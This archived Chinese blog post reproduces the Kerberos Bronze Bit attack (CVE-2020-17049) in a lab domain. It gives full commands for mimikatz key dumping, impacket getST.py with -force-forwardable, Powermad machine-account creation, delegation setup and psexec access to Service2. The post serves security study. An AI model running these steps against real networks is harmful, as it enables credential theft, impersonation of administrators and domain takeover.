---
title: Kerberos Bronze Bit Attack 绕过约束委派限制 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/kerberos-bronze-bit-attack
published_at: '2020-12-22'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Kerberos
summary: Kerberos Bronze Bit Attack又称Kerberos青铜比特攻击，由国外netspi安全研究员Jake Karnes发现的漏洞，并且申请了CVE-2020-17049编号。
license: 版权归原作者所有
content_hash: sha256:f0729c8cab77712cce7e9b1325adbb0180f2f066cf851c2b89de555f6f655138
---

> **原文标题**：Kerberos Bronze Bit Attack 绕过约束委派限制 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/kerberos-bronze-bit-attack>
> **发布日期**：2020-12-22 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)

# Kerberos Bronze Bit Attack 绕过约束委派限制

Kerberos Bronze Bit Attack又称Kerberos青铜比特攻击，由国外netspi安全研究员Jake Karnes发现的漏洞，并且申请了CVE-2020-17049编号。

Y4er2020年12月22日3 分钟阅读

[#Kerberos](/tags/Kerberos/)

文章目录

[概述](#概述)[传统的约束委派绕过](#传统的约束委派绕过)[基于资源的约束委派绕过](#基于资源的约束委派绕过)[总结](#总结)[参考](#参考)

Kerberos Bronze Bit Attack又称Kerberos青铜比特攻击，由国外netspi安全研究员Jake Karnes发现的漏洞，并且申请了CVE-2020-17049编号。

## 概述

该漏洞解决了两个问题

1. 禁止协议转换/协议过渡
2. 受保护的用户和敏感用户不能被委派

具体设置表现为DC上设置Service1计算机账户为“仅使用Kerberos”而非“使用任何身份验证协议”

![image.png](./images/01.webp)

spn服务账户sql设置为“敏感用户不能被委派”或者添加到“受保护的组”中（两者任选其一）

![image.png](./images/02.webp)

![image.png](./images/03.webp)

![image.png](./images/04.webp)

利用场景：

1. 传统的约束委派
2. 基于资源的约束委派（滥用域账户的MachineAccountQuota属性）

下面进行复现

## 传统的约束委派绕过

模拟场景

1. 已经爆破了一个用户[jack@test.local](mailto:jack@test.local) 密码为`test123!@#`
2. 拿到Service1的hash
3. Service1对Service2有信任的约束关系
4. 攻击者充当Service1向Service2申请票据从而ptt到Service2

首先尝试常规的约束委派利用（[参考我之前的文章](https://y4er.com/post/kerberos-constrained-delegation/)）

![image.png](./images/05.webp)

报错，说明这是“敏感用户不能被委派”和“受保护的组”的原因。

然后尝试Kerberos Bronze Bit Attack

首先需要Service1的hash和aeskey（这里可以通过提权获取Service1的hash，我这里使用Service1的本地管理员账号抓取）

```
runas /user:Service1\administrator mimikatz
privilege::debug
sekurlsa::ekeys
```

![image.png](./images/06.webp)

然后使用最新版的impacket请求票据

```
python3 getST.py -spn cifs/Service2.test.local -impersonate administrator -hashes AAD3B435B51404EEAAD3B435B51404EE:aa09cecb1728cd5cad6e779c7f370563 -aesKey 71f9caf9203575bbbe760e6a669d90cbe39be0b5a442496295e2f63990ee858f test.local/Service1 -force-forwardable
```

![image.png](./images/07.webp)

这样绕过了“敏感用户不能被委派”和“受保护的组”利用约束委派拿下来了Service2。

## 基于资源的约束委派绕过

先配置环境，首先删除上一步service1的委派权限

![image.png](./images/08.webp)

用adsi编辑器赋予域用户jack对service2写入权限

![image.png](./images/09.webp)

开始利用，首先需要通过powermad新加入一个计算机账户AttackerService，密码为AttackerServicePassword，用域账户jack登录service1

```
Import-Module .\Powermad\powermad.ps1
New-MachineAccount -MachineAccount AttackerService -Password $(ConvertTo-SecureString 'AttackerServicePassword' -AsPlainText -Force)
```

![image.png](./images/10.webp)

因为密码是我们自定义的，所以可以用mimikatz计算出hash

![image.png](./images/11.webp)

然后使用PowerShell Active Directory模块添加基于资源的约束委派，即从AttackerService到Service2的传入信任关系。

`Microsoft.ActiveDirectory.Management.dll`在安装powershell模块Active Directory后生成，默认只在域控上有，可以从域控上导出。

```
Import-Module .\Microsoft.ActiveDirectory.Management.dll
Get-ADComputer AttackerService #确认机器账户已经被添加
Set-ADComputer Service2 -PrincipalsAllowedToDelegateToAccount AttackerService$
Get-ADComputer Service2 -Properties PrincipalsAllowedToDelegateToAccount
```

![image.png](./images/12.webp)

设置好基于资源的约束委派之后就可以模拟用户申请票据了。

```
python3 getST.py -spn cifs/Service2.test.local -impersonate administrator -hashes 830f8df592f48bc036ac79a2bb8036c5:830f8df592f48bc036ac79a2bb8036c5 -aesKey 2a62271bdc6226c1106c1ed8dcb554cbf46fb99dda304c472569218c125d9ffc test.local/AttackerService -force-forwardable
```

hashes和aesKey参数来自于添加的机器用户AttackerService，mimikatz可以计算。

```
export KRB5CCNAME=administrator.ccache
python3 psexec.py -no-pass -k Service2.test.local
```

![image.png](./images/13.webp)

## 总结

Kerberos Bronze Bit Attack可以绕过“敏感用户不能被委派”和“受保护的组”进一步利用约束委派，扩大了Kerberos的攻击面。

## 参考

1. <https://blog.netspi.com/cve-2020-17049-kerberos-bronze-bit-attack/>

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**C#免杀之自实现DNS服务器传输shellcode**](/posts/csharp-dns-server-shellcode/)

[下一篇 →**XXE到域控复现(基于资源的约束委派)**](/posts/xxe-to-dc-replay/)

Continue reading

## 相关文章

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2020年12月12日3 分钟阅读

## [XXE到域控复现(基于资源的约束委派)](/posts/xxe-to-dc-replay/)

概述 本文主要复现该文章中XXE中继的部分，主要利用的技术为通过XXE实现NTLM中继从而添加基于资源约束委派，最后拿到webdav的TGS票据。

[#Kerberos](/tags/Kerberos/)

[→](/posts/xxe-to-dc-replay/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2020年12月12日4 分钟阅读

## [Kerberos协议之基于资源的约束委派](/posts/kerberos-resource-based-constrained-delegation/)

在之前的约束委派文章中提到，如果配置受约束的委派，必须拥有SeEnableDelegation特权，该特权是敏感的，通常仅授予域管理员。为了使用户/资源更加独立，Windows Server 2012中引入了基于资源的约束委派。基于资源的约束委派允许资源配置受信任的帐户委派给他们。

[#Kerberos](/tags/Kerberos/)

[→](/posts/kerberos-resource-based-constrained-delegation/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2020年12月12日2 分钟阅读

## [Kerberos协议之约束委派](/posts/kerberos-constrained-delegation/)

概述 因为非约束委派的不安全性，约束委派应运而生。在2003之后微软引入了非约束委派，对Kerberos引入S4U，包含了两个子协议S4U2self、S4U2proxy。

[#Kerberos](/tags/Kerberos/)

[→](/posts/kerberos-constrained-delegation/)
